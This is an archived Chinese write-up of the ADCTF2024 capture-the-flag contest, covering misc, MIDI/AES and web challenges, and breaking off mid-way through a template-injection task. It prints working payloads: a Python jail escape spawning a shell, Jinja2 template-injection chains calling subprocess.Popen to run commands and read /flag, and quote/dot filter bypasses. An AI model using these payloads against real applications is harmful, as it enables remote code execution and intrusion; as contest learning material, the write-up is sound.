---
title: ADCTF2024 个人Writeup
author: GamerNoTitle
blog_name: GamerNoTitle
blog_url: https://bili33.top/
source_url: https://bili33.top/posts/adctf2024-writeup
published_at: '2024-12-07'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
- ADCTF
summary: The blog of a fameless developer & CTFer. Tech Otakus Save the World.
license: 版权归原作者所有
content_hash: sha256:b7110e864144c11276742562922efdad45298005aa370c632cf754cab0666e41
---

> **原文标题**：ADCTF2024 个人Writeup
> **作者 / 博客**：GamerNoTitle（[GamerNoTitle](https://bili33.top/)）
> **原文链接**：<https://bili33.top/posts/adctf2024-writeup>
> **发布日期**：2024-12-07 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

本页目录

1. [MISC](#misc)
2. [[Easy] nolibc](#easy-nolibc)
3. [[Easy] py_jail](#easy-py_jail)
4. [[Easy] [Black MIDI] Bad Apple!!](#easy-black-midi-bad-apple)
5. [WEB](#web)
6. [[Easy] Sign_in_ADCTF](#easy-sign_in_adctf)
7. [[Easy] sst1](#easy-sst1)
8. [[Easy] lottery](#easy-lottery)
9. [[Normal] sst2](#normal-sst2)
10. [[Easy] onlineJava](#easy-onlinejava)
11. [[Easy] xxe](#easy-xxe)
12. [try.dtd](#trydtd)
13. [tmpass.xml](#tmpassxml)
14. [PWN](#pwn)
15. [[Easy] meow](#easy-meow)
16. [[Easy] binsh](#easy-binsh)
17. [非预期做法](#非预期做法)
18. [预期做法](#预期做法)
19. [[Easy] ret2text（赛后出）](#easy-ret2text赛后出)
20. [REVERSE](#reverse)
21. [[Easy] checkin](#easy-checkin)
22. [CRYPTO](#crypto)
23. [[Normal] Use_Many_Time](#normal-use_many_time)
24. [[Normal] Too_Close_To_Sqrt](#normal-too_close_to_sqrt)
25. [[Normal] One_Way_Function](#normal-one_way_function)
26. [麻烦点的做法](#麻烦点的做法)
27. [简单点的做法](#简单点的做法)
28. [[Normal] One_Key_Pad](#normal-one_key_pad)
29. [[Normal] Check_Your_Factor_Database](#normal-check_your_factor_database)
30. [END](#end)

# MISC

## **[Easy]** nolibc

> 坏了，刚刚不小心 **把 libc 删掉了** ，输入什么都没用了，怎么办呜呜呜 T_T。
>
> 求求你惹，能不能帮我把一份重要文件 ~~（指 flag）~~ 拿出来，待会儿就要用惹xwx。

> NOTE
>
> rkk是不是做了MoeCTF的那个题所以出了这个……

这题我直接把我MoeCTF的Payload拿过来用的，但是跟那个题目不一样的地方在于我们不知道flag在哪里，所以我先试试看看当前目录的东西

当然，没有libc，我们是用不了`ls`的，所以我用了`echo *`

![](./images/01.webp)

得到flag的文件名为`4La9-83c566f8`，还是因为没有libc，所以没有`cat`，所以用`while`+`read`

```bash
$ while IFS= read -r line; do echo "$line"; done < 4La9-83c566f8
```

然后就得到flag了

![](./images/02.webp)

## **[Easy]** py_jail

连接题目得到源码

```python
code = input('> ') + '\n'

while True:
    _ = input()
    if _ == 'EOF':
        break
    code += _ + '\n'
print(code)
assert code.isascii()

for c in '(':
    assert c not in code
try:
    exec(code)
except Exception as e:
    print('Exception!', str(e))
```

这里是把条件限定在了不能用小括号并且只能用ASCII字符，所以我们就不能用花体字（同字母但是非ASCII）来逃逸了

稍微搜了一下，发现可以用魔术方法，我先把我的payload放这里

```python
from os import system as __getattr__
from __main__ import sh
EOF
```

`__getattr__`是Python自带的一个方法，当访问一个对象不存在的对象属性的时候就会被调用，在这里我们用`from os import system as __getattr__`提前把 `__getattr__`改成了`system`函数

接着，从`from __main__ import sh`，我们正在运行的程序会被Python认为是`__main__`模块，而`sh`是这个模块里面不存在的一个属性，所以`__getattr__`会被调用，而我们的属性名为`sh`，所以本来是`__getattr__("sh")`会被拼接成`system("sh")`，达到了获得shell的目的

接着就是读取flag了，这个就没啥好说的了

![](./images/03.webp)

## **[Easy]** [Black MIDI] Bad Apple!!

> rk 最近想起了几年前看的 *黑乐谱* 视频，想着自己能不能也编出一套黑乐谱。
>
> 为了学习黑乐谱，于是开始学习使用 MIDI 编辑器，开始尝试的第一步。
>
> 你能不能找出来 rk 学习时在 MIDI 里夹带的私货？

> NOTE
>
> Bad Apple = BA = Base + AES
>
> QED.

把MIDI丢到Audacity看，逐个轨道观察，发现第13轨道有类似于摩斯电码的东西

![](./images/04.webp)

转移出来得到`TOHOMUSICDAISUKI`

![](./images/05.webp)

然后在rkk的助攻下，下了个专业（真的专业吗）的MIDI编辑器看

![](./images/06.webp)

发现第12轨道有名称`flag`，并且刚刚的13轨道名称为`key`，于是联想到AES加密

![](./images/07.webp)

在这编辑器里把其他轨道都删除，然后只保留12轨道，另存为文件，丢入010Editor，发现除了下图红框部分，下面的内容都可以每9个字节分为一组，并且有固定的格式`00 9C {31} 40 9E 00 8C {31} 00`，其中`{31}`处是可变的，猜测为音符对应的十六进制

![](./images/08.webp)

写个脚本提取出来

```python
def extract_variable_numbers(hex_file_path):
    with open(hex_file_path, 'rb') as f:
        data = f.read()

    # 去除文件头和相关信息
    data = data[49:]

    # 初始化提取的数字列表
    variable_numbers = []

    # 9个一组
    for i in range(0, len(data) - 8, 9):
        group = data[i:i+9]
        print(group)
        # 判断当前组是否符合格式
        if len(group) == 9:
            if group[:2] == b'\x00\x9C' and group[3:5] == b'\x40\x9E' and group[5:6] == b'\x00' and group[6:7] == b'\x8C' and group[8:9] == b'\x00':
                # 提取出中间的数据部分
                variable_numbers.append(group[2:3].hex())

            else:
                break  # 不符合格式则停止提取

    return variable_numbers

hex_file_path = 'flag.mid'  # 只有13轨道的MIDI文件
numbers = extract_variable_numbers(hex_file_path)

print("Numbers: " + " ".join(numbers))
```

可以得到十六进制数据

```
31 47 41 45 4e 43 75 6d 36 6d 79 54 39 44 4a 6e 31 4f 6e 65 2b 52 70 61 41 5a 50 50 2f 73 38 78 45 45 2f 69 53 46 34 79 75 2b 44 72 77 73 72 2b 54 68 59 4f 71 49 47 30 73 54 38 55 59 58 48 30 45 38 31 6b 6a 6d 67 31 44 42 53 49 55 41 38 32 33 79 33 74 51 32 55 58 4d 33 33 36 45 55 51 57 73 4b 62 61 65 73 71 70 58 54 4d 3d
```

再来个AES解密脚本（注意这里密文的padding有问题），这里是猜测了向量跟密钥一样

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import base64

def aes_decrypt(ciphertext_base64, key):
    ciphertext = base64.b64decode(ciphertext_base64)

    # 将密钥转为字节
    key_bytes = key.encode('utf-8')

    iv = key_bytes[:AES.block_size]

    # 初始化 AES 解密器
    cipher = AES.new(key_bytes, AES.MODE_CBC, iv)

    try:
        decrypted_data = cipher.decrypt(ciphertext)
    except ValueError as e:
        print(f"解密失败: {e}")
        decrypted_data = None

    if decrypted_data is None:
        return "解密失败"

    return decrypted_data.decode('utf-8', errors='ignore')

ciphertext_base64 = "1GAENCum6myT9DJn1One+RpaAZPP/s8xEE/iSF4yu+Drwsr+ThYOqIG0sT8UYXH0E81kjmg1DBSIUA823y3tQ2UXM336EUQWsKbaesqpXTM="
key = "TOHOMUSICDAISUKI"

decrypted_text = aes_decrypt(ciphertext_base64, key)
print("解密后的文本:", decrypted_text)
```

发现解密出来为乱码

![](./images/09.webp)

然后我又去对了个思路，结果rkk跟我说摩斯电码不分大小写

![](./images/10.webp)

行吧，吃了没经验的亏，把key改为小写后得到flag：`flag{h0orAy!y0U_v3_a1r3@dY_l33rnt_a_1ittl3_b17_aB0uT_b1ak_m1dI}`

![](./images/11.webp)

下面附上一个其他选手的提取脚本

```python
from mido import MidiFile
import base64

midi = MidiFile("[Black MIDI] Bad Apple!!.mid")

track = midi.tracks[12]
high_notes = []

for msg in track:
    if msg.type == "note_on" and msg.velocity > 0:
        if msg.note > 0:
            high_notes.append(msg.note)

print("高音值序列:", high_notes)

ascii = "".join(chr(note) for note in high_notes)
print("ASCII 解码结果:", ascii)
```

# WEB

## **[Easy]** Sign_in_ADCTF

> 出题人: Ak1M1O

> `11811` 端口对应为 HTTP 服务，请通过 **浏览器** 及 **其他 HTTP 相关工具** 进行访问

M1O 在宣讲会中签到签退失败，这次他一定要签到成功

打开是一个网页，按F12发现hint

![](./images/12.webp)

然后凭借手速调用后，提示flag在图片里

![](./images/13.webp)

在图片的备注中发现要在公众号发送关键词

![](./images/14.webp)

然后发送了就得到flag了

![](./images/15.webp)

## **[Easy]** sst1

> 出题人: unknown

> `11811` 端口对应为 HTTP 服务，请通过 **浏览器** 及 **其他 HTTP 相关工具** 进行访问

这是一个超有趣的 CTF 题目～

基于 *Flask* 的应用，隐藏着一个小小漏洞哦～

你需要通过巧妙地构造输入，绕过一些简单的过滤，触发代码执行，从而拿到 flag！

加油呀，快来挑战一下这个小小的漏洞吧！

看提示明显SSTI题目，顺带得到如下的源码

```python
from flask import Flask, request, render_template_string
from hashlib import md5

app = Flask(__name__)

# 黑名单字符
black_list = ['[', '\'']

# WAF 检测函数
def waf(name):
    for x in black_list:
        if x in name.lower():
            print(x)
            return True
    return False

# 主页路由
@app.route('/')
def index():
    return open(__file__).read()  # 读取并返回当前文件的内容

# 处理用户提交的实验路由
@app.post('/exp')
def user():
    exp = request.form.get("exp")
    digest = request.form.get("digest")

    # 检查 exp 和 digest 是否存在
    if not exp:
        return 'need exp'
    if not digest:
        return 'need digest'

    # 检查 digest 是否匹配 exp 的 MD5 哈希
    if not digest == md5(exp.encode()).hexdigest():
        return 'digest not match'

    # 检查 exp 是否包含黑名单字符
    if waf(exp):
        return "No hacker"

    # 渲染用户输入的模板
    return render_template_string(exp)

if __name__ == '__main__':
    # 运行 Flask 应用
    app.run("0.0.0.0", port=11111)
```

看起来就是把payload丢在exp里面，但是digest会进行md5计算，当md5值与digest相等时才会运行payload

并且，题目禁用了`[`和`'`，这两个很好绕过，`'`可以用`"`直接代替，而`[]`可以用`<super>.__getitem__(index)`来代替，先顺手写个脚本

```python
import httpx
from hashlib import md5
import html

client = httpx.Client(
    headers={
        "Authorization": "Basic dXNlcjpmNjRhNmFjMDY2Yjg5YzRiNTczOTg3ODE4Y2RiYzM0Ng=="
    }
)

while True:
    payload = input("Payload> ").replace("'", '"')
    digest = md5(payload.encode()).hexdigest()
    response = client.post(
        "http://120.76.118.202:33025/exp", data={"exp": payload, "digest": digest}
    )
    print(html.unescape(response.text))
```

然后就是不断尝试的环节，先用`{{''.__class__.__mro__.__getitem__(1)}}`得到object，然后调用`__subclasses__()`找到所有的子类，得到了下面这个特别特别长的list

```python
[<class 'type'>, <class 'async_generator'>, <class 'int'>, <class 'bytearray_iterator'>, <class 'bytearray'>, <class 'bytes_iterator'>, <class 'bytes'>, <class 'builtin_function_or_method'>, <class 'callable_ 'PyCapsule'>, <class 'cell'>, <class 'classmethod_descriptor'>, <class 'classmethod'>, <class 'code'>, <class 'complex'>, <class 'coroutine'>, <class 'dict_items'>, <class 'dict_itemiterator'>, <class 'dict_ass 'dict_valueiterator'>, <class 'dict_keys'>, <class 'mappingproxy'>, <class 'dict_reverseitemiterator'>, <class 'dict_reversekeyiterator'>, <class 'dict_reversevalueiterator'>, <class 'dict_values'>, <clas
'ellipsis'>, <class 'enumerate'>, <class 'float'>, <class 'frame'>, <class 'frozenset'>, <class 'function'>, <class 'generator'>, <class 'getset_descriptor'>, <class 'instancemethod'>, <class 'list_iterator'>erseiterator'>, <class 'list'>, <class 'longrange_iterator'>, <class 'member_descriptor'>, <class 'memoryview'>, <class 'method_descriptor'>, <class 'method'>, <class 'moduledef'>, <class 'module'>, <class 'oclass 'pickle.PickleBuffer'>, <class 'property'>, <class 'range_iterator'>, <class 'range'>, <class 'reversed'>, <class 'symtable entry'>, <class 'iterator'>, <class 'set_iterator'>, <class 'set'>, <class 'slticmethod'>, <class 'stderrprinter'>, <class 'super'>, <class 'traceback'>, <class 'tuple_iterator'>, <class 'tuple'>, <class 'str_iterator'>, <class 'str'>, <class 'wrapper_descriptor'>, <class 'types.Generianext_awaitable'>, <class 'async_generator_asend'>, <class 'async_generator_athrow'>, <class 'async_generator_wrapped_value'>, <class 'coroutine_wrapper'>, <class 'InterpreterID'>, <class 'managedbuffer'>, <cer'>, <class 'types.SimpleNamespace'>, <class 'NoneType'>, <class 'NotImplementedType'>, <class 'weakref.CallableProxyType'>, <class 'weakref.ProxyType'>, <class 'weakref.ReferenceType'>, <class 'types.UnionTodingMap'>, <class 'fieldnameiterator'>, <class 'formatteriterator'>, <class 'BaseException'>, <class 'hamt'>, <class 'hamt_array_node'>, <class 'hamt_bitmap_node'>, <class 'hamt_collision_node'>, <class 'keys'>, <class 'items'>, <class '_contextvars.Context'>, <class '_contextvars.ContextVar'>, <class '_contextvars.Token'>, <class 'Token.MISSING'>, <class 'filter'>, <class 'map'>, <class 'zip'>, <class '_frozen_ock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib.BuiltinImporter'>, <class '_frozen_import'>, <class '_frozen_importlib._ImportLockContext'>, <class '_thread.lock'>, <class '_thread.RLock'>, <class '_thread._localdummy'>, <class '_thread._local'>, <class '_io._IOBase'>, <class '_io._BytesIOBuffer'rementalNewlineDecoder'>, <class 'posix.ScandirIterator'>, <class 'posix.DirEntry'>, <class '_frozen_importlib_external.WindowsRegistryFinder'>, <class '_frozen_importlib_external._LoaderBasics'>, <class '_frernal.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.PathFinder'>, <class '_frozen_importlib_exter
<class 'codecs.Codec'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class '_abc._abc_data'>, <class 'abc.ABCtions.abc.Hashable'>, <class 'collections.abc.Awaitable'>, <class 'collections.abc.AsyncIterable'>, <class 'collections.abc.Iterable'>, <class 'collections.abc.Sized'>, <class 'collections.abc.Container'>, <cabc.Callable'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class '_sitebuiltins._Helper'>, <class '_distutils_hack._TrivialRe'>, <class '_distutils_hack.Dist <class '_distutils_hack.shim'>, <class '__future__._Feature'>, <class 'itertools.accumulate'>, <class 'itertools.combinations'>, <class 'itertools.combinations_with_replacement'>, <class 'itertools.cycle'>, dropwhile'>, <class 'itertools.takewhile'>, <class 'itertools.islice'>, <class 'itertools.starmap'>, <class 'itertools.chain'>, <class 'itertools.compress'>, <class 'itertools.filterfalse'>, <class 'itertoolsitertools.zip_longest'>, <class 'itertools.pairwise'>, <class 'itertools.permutations'>, <class 'itertools.product'>, <class 'itertools.repeat'>, <class 'itertools.groupby'>, <class 'itertools._grouper'>, <cle'>, <class 'itertools._tee_dataobject'>, <class 'operator.attrgetter'>, <class 'operator.itemgetter'>, <class 'operator.methodcaller'>, <class 'reprlib.Repr'>, <class 'collections.deque'>, <class '_collectio'>, <class '_collections._deque_reverse_iterator'>, <class '_collections._tuplegetter'>, <class 'collections._Link'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'functools 'functools._lru_cache_wrapper'>, <class 'functools.KeyWrapper'>, <class 'functools._lru_list_elem'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_proontextlib.ContextDecorator'>, <class 'contextlib.AsyncContextDecorator'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'enum.auto'>, <enum 'Enum'>, <class 're 're.Match'>, <class '_sre.SRE_Scanner'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'typing._Final'>, <class 'typing._Immutable'>, peVarLike'>, <class 'typing.Generic'>, <class 'typing._TypingEmpty'>, <class 'typing._TypingEllipsis'>, <class 'typing.Annotated'>, <class 'typing.NamedTuple'>, <class 'typing.TypedDict'>, <class 'typing.NewTing.io'>, <class 'typing.re'>, <class '_json.Scanner'>, <class '_json.Encoder'>, <class 'json.decoder.JSONDecoder'>, <class 'json.encoder.JSONEncoder'>, <class 'select.poll'>, <class 'select.epoll'>, <class 'ctor'>, <class '_socket.socket'>, <class 'array.array'>, <class 'array.arrayiterator'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condhreading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'socketserver.BaseServer'>, <class 'socketserver.ForkingMixIn'>, <class 'socketserver._NoThreadtserver.ThreadingMixIn'>, <class 'socketserver.BaseRequestHandler'>, <class 'datetime.date'>, <class 'datetime.time'>, <class 'datetime.timedelta'>, <class 'datetime.tzinfo'>, <class 'ast.AST'>, <class 'weakr>, <class 'weakref.finalize'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class '_random.Random'>, <class '_sha512.sha384'>, <class '_sha512.sha512'>, <class 'urllib.parse._ResultM
'urllib.parse._ResultMixinBytes'>, <class 'urllib.parse._NetlocResultMixinBase'>, <class 'calendar._localized_month'>, <class 'calendar._localized_day'>, <class 'calendar.Calendar'>, <class 'calendar.differen 'email._parseaddr.AddrlistClass'>, <class '_struct.Struct'>, <class '_struct.unpack_iterator'>, <class 'string.Template'>, <class 'string.Formatter'>, <class 'email.charset.Charset'>, <class 'email.header.Heail.header._ValueFormatter'>, <class 'email._policybase._PolicyBase'>, <class 'email.feedparser.BufferedSubFile'>, <class 'email.feedparser.FeedParser'>, <class 'email.parser.Parser'>, <class 'email.parser.Bys 'email.message.Message'>, <class 'http.client.HTTPConnection'>, <class '_ssl._SSLContext'>, <class '_ssl._SSLSocket'>, <class '_ssl.MemoryBIO'>, <class '_ssl.SSLSession'>, <class '_ssl.Certificate'>, <class <class 'mimetypes.MimeTypes'>, <class 'zlib.Compress'>, <class 'zlib.Decompress'>, <class '_bz2.BZ2Compressor'>, <class '_bz2.BZ2Decompressor'>, <class '_lzma.LZMACompressor'>, <class '_lzma.LZMADecompressorze.Untokenizer'>, <class 'traceback._Sentinel'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class 'logging.LogRecord'>, <class 'logging.PercentStyle'>, <class 'logging.Formatteng.BufferingFormatter'>, <class 'logging.Filter'>, <class 'logging.Filterer'>, <class 'logging.PlaceHolder'>, <class 'logging.Manager'>, <class 'logging.LoggerAdapter'>, <class 'werkzeug._internal._Missing'>,e._MarkupEscapeHelper'>, <class 'werkzeug.exceptions.Aborter'>, <class 'werkzeug.datastructures.mixins.ImmutableListMixin'>, <class 'werkzeug.datastructures.mixins.ImmutableHeadersMixin'>, <class '_hashlib.HAhlib.HMAC'>, <class '_blake2.blake2b'>, <class '_blake2.blake2s'>, <class 'tempfile._RandomNameSequence'>, <class 'tempfile._TemporaryFileCloser'>, <class 'tempfile._TemporaryFileWrapper'>, <class 'tempfile.Se'>, <class 'tempfile.TemporaryDirectory'>, <class 'urllib.request.Request'>, <class 'urllib.request.OpenerDirector'>, <class 'urllib.request.BaseHandler'>, <class 'urllib.request.HTTPPasswordMgr'>, <class 'uractBasicAuthHandler'>, <class 'urllib.request.AbstractDigestAuthHandler'>, <class 'urllib.request.URLopener'>, <class 'urllib.request.ftpwrapper'>, <class 'werkzeug.datastructures.auth.Authorization'>, <clasructures.auth.WWWAuthenticate'>, <class 'ast.NodeVisitor'>, <class 'dis.Bytecode'>, <class 'inspect.BlockFinder'>, <class 'inspect._void'>, <class 'inspect._empty'>, <class 'inspect.Parameter'>, <class 'inspe>, <class 'inspect.Signature'>, <class 'werkzeug.datastructures.headers.Headers'>, <class 'werkzeug.datastructures.file_storage.FileStorage'>, <class 'werkzeug.datastructures.range.IfRange'>, <class 'werkzeugnge.Range'>, <class 'werkzeug.datastructures.range.ContentRange'>, <class 'dataclasses._HAS_DEFAULT_FACTORY_CLASS'>, <class 'dataclasses._MISSING_TYPE'>, <class 'dataclasses._KW_ONLY_TYPE'>, <class 'dataclass
<class 'dataclasses.InitVar'>, <class 'dataclasses.Field'>, <class 'dataclasses._DataclassParams'>, <class 'werkzeug.sansio.multipart.Event'>, <class 'werkzeug.sansio.multipart.MultipartDecoder'>, <class 'werpart.MultipartEncoder'>, <class 'importlib._abc.Loader'>, <class 'pkgutil.ImpImporter'>, <class 'pkgutil.ImpLoader'>, <class 'unicodedata.UCD'>, <class 'hmac.HMAC'>, <class 'werkzeug.wsgi.ClosingIterator'>, <gi.FileWrapper'>, <class 'werkzeug.wsgi._RangeWrapper'>, <class 'werkzeug.formparser.FormDataParser'>, <class 'werkzeug.formparser.MultiPartParser'>, <class 'werkzeug.user_agent.UserAgent'>, <class 'werkzeug.uest'>, <class 'werkzeug.sansio.response.Response'>, <class 'werkzeug.wrappers.response.ResponseStream'>, <class 'werkzeug.test.EnvironBuilder'>, <class 'werkzeug.test.Client'>, <class 'werkzeug.test.Cookie'>.local.Local'>, <class 'werkzeug.local.LocalManager'>, <class 'werkzeug.local._ProxyLookup'>, <class 'decimal.Decimal'>, <class 'decimal.Context'>, <class 'decimal.SignalDictMixin'>, <class 'decimal.ContextMaumbers.Number'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>, <class 'platform._Processor'>, <class 'uuid.UUID'>, <class 'flask.json.provider.JSONProvider'>, <class 'gettext.NullTranslatick._compat._FixupStream'>, <class 'click._compat._AtomicFile'>, <class 'click.utils.LazyFile'>, <class 'click.utils.KeepOpenFile'>, <class 'click.utils.PacifyFlushWrapper'>, <class 'click.types.ParamType'>, er.Option'>, <class 'click.parser.Argument'>, <class 'click.parser.ParsingState'>, <class 'click.parser.OptionParser'>, <class 'click.formatting.HelpFormatter'>, <class 'click.core.Context'>, <class 'click.co
<class 'click.core.Parameter'>, <class 'werkzeug.routing.converters.BaseConverter'>, <class 'difflib.SequenceMatcher'>, <class 'difflib.Differ'>, <class 'difflib.HtmlDiff'>, <class 'pprint._safe_key'>, <classnter'>, <class 'werkzeug.routing.rules.RulePart'>, <class 'werkzeug.routing.rules.RuleFactory'>, <class 'werkzeug.routing.rules.RuleTemplate'>, <class 'werkzeug.routing.matcher.State'>, <class 'werkzeug.routichineMatcher'>, <class 'werkzeug.routing.map.Map'>, <class 'werkzeug.routing.map.MapAdapter'>, <class '_csv.Dialect'>, <class '_csv.reader'>, <class '_csv.writer'>, <class 'csv.Dialect'>, <class 'csv.DictReadDictWriter'>, <class 'csv.Sniffer'>, <class 'pathlib._Flavour'>, <class 'pathlib._Accessor'>, <class 'pathlib._Selector'>, <class 'pathlib._TerminatingSelector'>, <class 'pathlib.PurePath'>, <class 'zipfile.Zzipfile.LZMACompressor'>, <class 'zipfile.LZMADecompressor'>, <class 'zipfile._SharedFile'>, <class 'zipfile._Tellable'>, <class 'zipfile.ZipFile'>, <class 'zipfile.Path'>, <class 'textwrap.TextWrapper'>, <cl.Finder'>, <class 'importlib.abc.MetaPathFinder'>, <class 'importlib.abc.PathEntryFinder'>, <class 'importlib.abc.ResourceReader'>, <class 'importlib.metadata.Sectioned'>, <class 'importlib.metadata.Deprecatetlib.metadata.FileHash'>, <class 'importlib.metadata.Distribution'>, <class 'importlib.metadata.DistributionFinder.Context'>, <class 'importlib.metadata.FastPath'>, <class 'importlib.metadata.Lookup'>, <classta.Prepared'>, <class 'blinker._utilities.Symbol'>, <class 'blinker.base.Signal'>, <class 'flask.cli.ScriptInfo'>, <class 'flask.ctx._AppCtxGlobals'>, <class 'flask.ctx.AppContext'>, <class 'flask.ctx.Request
'_pickle.Pdata'>, <class '_pickle.PicklerMemoProxy'>, <class '_pickle.UnpicklerMemoProxy'>, <class '_pickle.Pickler'>, <class '_pickle.Unpickler'>, <class 'pickle._Framer'>, <class 'pickle._Unframer'>, <class>, <class 'pickle._Unpickler'>, <class 'jinja2.bccache.Bucket'>, <class 'jinja2.bccache.BytecodeCache'>, <class 'jinja2.utils.MissingType'>, <class 'jinja2.utils.LRUCache'>, <class 'jinja2.utils.Cycler'>, <clJoiner'>, <class 'jinja2.utils.Namespace'>, <class 'jinja2.nodes.EvalContext'>, <class 'jinja2.nodes.Node'>, <class 'jinja2.visitor.NodeVisitor'>, <class 'jinja2.idtracking.Symbols'>, <class 'jinja2.compiler. 'jinja2.compiler.Frame'>, <class 'jinja2.runtime.TemplateReference'>, <class 'jinja2.runtime.Context'>, <class 'jinja2.runtime.BlockReference'>, <class 'jinja2.runtime.LoopContext'>, <class 'jinja2.runtime.Mnja2.runtime.Undefined'>, <class 'jinja2.lexer.Failure'>, <class 'jinja2.lexer.TokenStreamIterator'>, <class 'jinja2.lexer.TokenStream'>, <class 'jinja2.lexer.Lexer'>, <class 'jinja2.parser.Parser'>, <class '.Environment'>, <class 'jinja2.environment.Template'>, <class 'jinja2.environment.TemplateModule'>, <class 'jinja2.environment.TemplateExpression'>, <class 'jinja2.environment.TemplateStream'>, <class 'jinja2r'>, <class 'flask.sansio.scaffold.Scaffold'>, <class 'itsdangerous.signer.SigningAlgorithm'>, <class 'itsdangerous.signer.Signer'>, <class 'itsdangerous._json._CompactJSON'>, <class 'flask.json.tag.JSONTag'>on.tag.TaggedJSONSerializer'>, <class 'flask.sessions.SessionInterface'>, <class 'flask.sansio.blueprints.BlueprintSetupState'>]
```

然后我用了点小技巧，把头尾的`[]`掐掉，然后把所有的`,` 替换为`\n`，就可以按照行号大概寻找到范围，然后搜索一下`subprocess`，找到行号为`338`，但是肯定不是338，因为这些数据并没有处理完全（例如图中348行就明显不对）

![](./images/16.webp)

然后继续使用`__getitem__()`尝试，最终确定索引为365

```python
Payload> {{''.__class__.__mro__.__getitem__(1).__subclasses__().__getitem__(365)}}
<class 'subprocess.Popen'>
```

然后就好办了，直接上手

```jinja
Payload> {{''.__class__.__mro__.__getitem__(1).__subclasses__().__getitem__(365)("whoami", shell=True,stdout=-1).communicate()[0].strip()}}
No hacker
```

emmmm，翻车了，发现`[]`没去掉，不过没所谓，可以不要那个`[0].strip()`的，直接删掉，然后试试`whoami`

```jinja
Payload> {{''.__class__.__mro__.__getitem__(1).__subclasses__().__getitem__(365)("whoami", shell=True,stdout=-1).communicate()}}
(b'root\n', None)
```

此时，我们已经得到shell权限了，直接cat一下flag就行了

```jinja
Payload> {{''.__class__.__mro__.__getitem__(1).__subclasses__().__getitem__(365)("cat /flag", shell=True,stdout=-1).communicate()}}
(b'flag{47bbff15-76de-4fa3-8a98-8e9dc5f7c08f}\n', None)
```

## **[Easy]** lottery

> 来抽个奖，签下到！
>
> 能不能抽到 flag，就看你是欧还是非 >w<！

> NOTE
>
> 非酋是永远出不来的，还是得上手段

一道签到题，打开网站就能看到有两个卡池，然后在控制台能翻json，里面有列表，在空池子发现`Name`为`Flag`的内容

![](./images/17.webp)

内容拿出来直接b64解码就行

![](./images/18.webp)

## **[Normal]** sst2

> 哇，黑名单变多了呀！这下题目更有挑战性啦～
>
> 不过，挑战越大，成就感也越强哦！

访问得到源码

```python
from flask import Flask, request, render_template_string
from hashlib import md5

app = Flask(__name__)

# 黑名单字符列表
black_list = ['\'', '"', 'lipsum', '.', '[']

def waf(name):
    # 遍历黑名单字符，如果在输入的字符串中发现，返回 True
    for x in black_list:
        if x in name.lower():
            print(x)
            return True
    return False

@app.route('/')
def index():
    return open(__file__).read()

@app.post('/exp')
def user():
    exp = request.form.get("exp")
    digest = request.form.get("digest")

    if not exp:
        return 'need exp'

    if not digest:
        return 'need digest'

    # 验证传递的 digest 是否与 exp 的 MD5 值匹配
    if not digest == md5(exp.encode()).hexdigest():
        return 'digest not match'

    # 如果 exp 中有黑名单字符，返回安全提示
    if waf(exp):
        return "No hacker"

    # 如果通过验证，返回渲染后的字符串
    return render_template_string(exp)

if __name__ == '__main__':
    app.run("0.0.0.0", port=11111)
```

发现黑名单完全禁用了引号，还有点，也就是说我们不能用`__getitem__`的方式来拿到object里面的函数了

经过简单的搜索以后，前辈师傅们的文章告诉我还有用`attr`来获取里面对象的方式，具体用法是这样的

- {{ obj|attr(dict_key_name) }}
- {{ obj|attr(pop)(index) }}

其中这个`pop`就是一个方法，其实就是调用attr.pop，所以要用pop首先得构造出pop，继续用SSTI第一题的那个脚本来方便自己做题

禁用了引号也有其他方式构造字符串，我这里用了dict的join，先构造出pop

```jinja
Payload> {% set pop=dict(po=a,p=b)|join %}{% print pop %}
pop
```

就得到了pop字符串，为了得到`__builtins__`，我还需要一个`__globals__`，用同样的方式弄出来

```jinja
Payload> {% set globals=dict(__globals=a,__=b)|join %}{% print globals %}
__globals__
```

我用了`url_for`来获取我所需要的对象

```jinja
Payload> {% set pop=dict(po=a,p=b)|join %}{% set globals=dict(__globals=a,__=b)|join %}{% set global_obj=url_for|attr(globals) %}{% print global_obj %}
```

然后就得到了`__globals__`，内容如下（太长了，我用GPT格式化了一下要不然很难看清）

```json
{
    '__name__': 'flask.app',
    '__doc__': None,
    '__package__': 'flask',
    '__loader__': <_frozen_importlib_external.SourceFileLoader object at 0x7f30c7a04bb0>,
    '__spec__': ModuleSpec(
        name='flask.app',
        loader=<_frozen_importlib_external.SourceFileLoader object at 0x7f30c7a04bb0>,
        origin='/usr/local/lib/python3.10/site-packages/flask/app.py'
    ),
    '__file__': '/usr/local/lib/python3.10/site-packages/flask/app.py',
    '__cached__': '/usr/local/lib/python3.10/site-packages/flask/__pycache__/app.cpython-310.pyc',
    '__builtins__': {
        '__name__': 'builtins',
        '__doc__': "Built-in functions, exceptions, and other objects.\n\nNoteworthy: None is the `nil' object; Ellipsis represents `...' in slices.",
        '__package__': '',
        '__loader__': <class '_frozen_importlib.BuiltinImporter'>,
